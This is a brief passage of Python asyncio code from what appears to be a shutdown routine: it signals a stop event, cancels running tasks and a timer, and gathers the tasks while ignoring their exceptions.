        ctx.stop.set()
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        if timer is not None:
            timer.cancel()